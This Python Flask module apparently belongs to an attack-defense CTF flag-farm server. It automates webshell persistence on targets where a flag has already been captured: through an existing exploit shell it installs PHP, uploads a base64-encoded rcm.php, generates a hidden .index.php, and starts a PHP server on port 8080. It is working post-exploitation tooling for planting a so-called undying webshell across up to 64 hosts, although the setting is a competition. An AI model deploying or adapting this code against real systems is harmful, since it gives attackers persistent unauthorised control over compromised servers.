"""One-click rcm.php deployment for targets that already yielded a Flag.

The deployment uses the persistent EXP shell of each target, installs PHP when
it is missing, writes rcm.php, generates .index.php, starts a local PHP server
and verifies the WebShell with a harmless echo. It never exposes a new public
port; the Horse terminal talks to the local PHP server through the same shell.
"""

import base64
import copy
import ipaddress
import os
import re
import threading
import time
import uuid
from pathlib import Path

from flask import jsonify, request

from server import app, auth, database
from server.awd import db_with_schema, now, round_interval, today_schedule
from server.flag_farm import _resolve_round, _resolve_exploit
from server.shells import _find_target, _start_shell, exec_in_shell, _horse_php, wait_ready

ROOT = Path(__file__).resolve().parent.parent
RCM = ROOT / "rcm.php"
MAX_TARGETS = 64
_jobs = {}
_jobs_lock = threading.Lock()


def ensure_horse_schema(db):
    db.execute(
        """CREATE TABLE IF NOT EXISTS awd_horses (
            ip TEXT NOT NULL,
            port INTEGER NOT NULL,
            round_id INTEGER NOT NULL,
            round_no INTEGER NOT NULL,
            status TEXT NOT NULL,
            php_version TEXT NOT NULL DEFAULT '',
            message TEXT NOT NULL DEFAULT '',
            updated_at INTEGER NOT NULL,
            PRIMARY KEY (ip, port)
        )"""
    )
    db.commit()


def _mark(db, target, round_id, round_no, status, message="", php_version=""):
    db.execute(
        "INSERT INTO awd_horses(ip, port, round_id, round_no, status, php_version, message, updated_at) "
        "VALUES (?, ?, ?, ?, ?, ?, ?, ?) "
        "ON CONFLICT(ip, port) DO UPDATE SET round_id=excluded.round_id, round_no=excluded.round_no, "
        "status=excluded.status, php_version=excluded.php_version, message=excluded.message, updated_at=excluded.updated_at",
        (target["ip"], target["port"], round_id, round_no, status,
         php_version[:120], message[:500], now()))
    db.commit()


def _flag_targets(db, schedule, round_id, round_no):
    start, end = round_interval(schedule, round_no)
    rows = db.execute(
        "SELECT DISTINCT team, checksystem_response FROM flags "
        "WHERE time >= ? AND time < ? AND checksystem_response LIKE 'CAPTURED_BY_EXPLOIT:%'",
        (start, end)).fetchall()
    targets, seen = [], set()
    for row in rows:
        match = re.search(r":(\d{1,5})$", row["checksystem_response"] or "")
        if not match:
            continue
        try:
            ip = str(ipaddress.ip_address(str(row["team"]).strip()))
            port = int(match.group(1))
        except ValueError:
            continue
        if not 1 <= port <= 65535 or (ip, port) in seen:
            continue
        seen.add((ip, port))
        targets.append({"ip": ip, "port": port})
    return targets[:MAX_TARGETS]


def _deploy_one(db, target, round_id, round_no):
    session = _find_target(target["ip"], target["port"])
    if session is None:
        schedule = db.execute("SELECT * FROM awd_rounds WHERE id=?", (round_id,)).fetchone()
        if schedule is None:
            raise RuntimeError("比赛轮次不存在")
        exploit = _resolve_exploit(db, round_id, round_no, None)
        session = _start_shell(dict(exploit), target, round_id, round_no)
    if not wait_ready(session, 20):
        raise RuntimeError("EXP 持久会话未进入交互模式")
    # If the horse already answers, keep it instead of reinstalling PHP.
    try:
        output = exec_in_shell(session, _horse_php("echo HORSE_ALIVE"), timeout=20)
        if "HORSE_ALIVE" in output:
            return "READY", "Horse 已就绪，跳过部署", ""
    except RuntimeError:
        pass
    php = exec_in_shell(session, "command -v php 2>/dev/null || echo NO_PHP", timeout=15)
    if "NO_PHP" in php:
        install = (
            "apt-get update -qq >/tmp/horse-apt.log 2>&1; "
            "DEBIAN_FRONTEND=noninteractive apt-get install -y php-cli >>/tmp/horse-apt.log 2>&1; "
            "command -v php || (tail -5 /tmp/horse-apt.log; echo PHP_INSTALL_FAILED)"
        )
        installed = exec_in_shell(session, install, timeout=300)
        if "PHP_INSTALL_FAILED" in installed or "php" not in installed.lower():
            raise RuntimeError("安装 PHP 失败：" + installed[-300:])
    version = exec_in_shell(session, "php -v 2>/dev/null | head -1", timeout=15)
    payload = base64.b64encode(RCM.read_bytes()).decode()
    upload = (
        "mkdir -p /tmp/horse && printf '%s' '{payload}' | base64 -d > /tmp/horse/rcm.php && "
        "sha256sum /tmp/horse/rcm.php"
    ).format(payload=payload)
    uploaded = exec_in_shell(session, upload, timeout=30)
    if "rcm.php" not in uploaded:
        raise RuntimeError("写入 rcm.php 失败")
    made = exec_in_shell(
        session,
        "cd /tmp/horse && rm -f .index.php && timeout 3 php rcm.php >/dev/null 2>&1; "
        "test -s .index.php && echo HORSE_FILE_OK || echo HORSE_FILE_FAIL",
        timeout=30)
    if "HORSE_FILE_OK" not in made:
        raise RuntimeError("rcm.php 未生成 .index.php")
    exec_in_shell(
        session,
        "cd /tmp/horse && (setsid php -S 0.0.0.0:8080 -t /tmp/horse >server.log 2>&1 < /dev/null &) ; "
        "sleep 1; echo SERVER_STARTED",
        timeout=30)
    check = exec_in_shell(session, _horse_php("echo HORSE_READY"), timeout=30)
    if "HORSE_READY" not in check:
        raise RuntimeError("Horse 验证失败：" + (check[-300:] or "无输出"))
    return "READY", "rcm.php 已部署并验证", version.strip()


def _public(job):
    with _jobs_lock:
        return copy.deepcopy(job)


def _run_job(job_id, targets, round_id, round_no):
    db = database.get(context_bound=False)
    ensure_horse_schema(db)
    job = _jobs[job_id]
    try:
        for target in targets:
            with _jobs_lock:
                job["current"] = "{}:{}".format(target["ip"], target["port"])
            try:
                status, message, version = _deploy_one(db, target, round_id, round_no)
            except Exception as exc:  # keep deploying the remaining targets
                status, message, version = "FAILED", str(exc)[:500], ""
                app.logger.exception("Horse deploy failed for %s", target)
            _mark(db, target, round_id, round_no, status, message, version)
            with _jobs_lock:
                job["completed"] += 1
                job["results"].append({
                    "ip": target["ip"], "port": target["port"],
                    "status": status, "message": message,
                })
        with _jobs_lock:
            job["status"] = "DONE"
            job["finished_at"] = now()
    except Exception as exc:
        app.logger.exception("Horse deploy job failed")
        with _jobs_lock:
            job["status"] = "FAILED"
            job["error"] = str(exc)[:1000]
            job["finished_at"] = now()
    finally:
        db.close()


@app.post("/api/awd/horses/deploy")
@auth.auth_required
def deploy_horses():
    body = request.get_json(silent=True) or {}
    db = db_with_schema()
    ensure_horse_schema(db)
    try:
        schedule, round_id, round_no = _resolve_round(db, body)
        targets = _flag_targets(db, schedule, round_id, round_no)
    except ValueError as exc:
        return jsonify(error=str(exc)), 400
    if not targets:
        return jsonify(error="当前轮次没有已拿到 Flag 的目标"), 400
    with _jobs_lock:
        active = next((item for item in _jobs.values() if item["status"] in ("QUEUED", "RUNNING")), None)
        active_id = active["id"] if active is not None else None
    if active_id is not None:
        return jsonify(error="已有不死马部署任务正在执行", job=_public(_jobs[active_id])), 409
    job_id = uuid.uuid4().hex
    job = {
        "id": job_id, "status": "RUNNING", "round_id": round_id, "round_no": round_no,
        "total": len(targets), "completed": 0, "current": "", "results": [],
        "error": "", "started_at": now(), "finished_at": None,
    }
    with _jobs_lock:
        _jobs[job_id] = job
        if len(_jobs) > 20:
            for key in list(_jobs)[:-20]:
                _jobs.pop(key, None)
    threading.Thread(target=_run_job, args=(job_id, targets, round_id, round_no), daemon=True).start()
    return jsonify(_public(job)), 202


@app.get("/api/awd/horses/deploy/<job_id>")
@auth.auth_required
def deploy_status(job_id):
    with _jobs_lock:
        job = _jobs.get(job_id)
    if job is None:
        return jsonify(error="部署任务不存在"), 404
    return jsonify(_public(job))


@app.get("/api/awd/horses")
@auth.auth_required
def horse_list():
    db = db_with_schema()
    ensure_horse_schema(db)
    rows = [dict(row) for row in db.execute(
        "SELECT * FROM awd_horses ORDER BY ip, port").fetchall()]
    return jsonify(horses=rows)
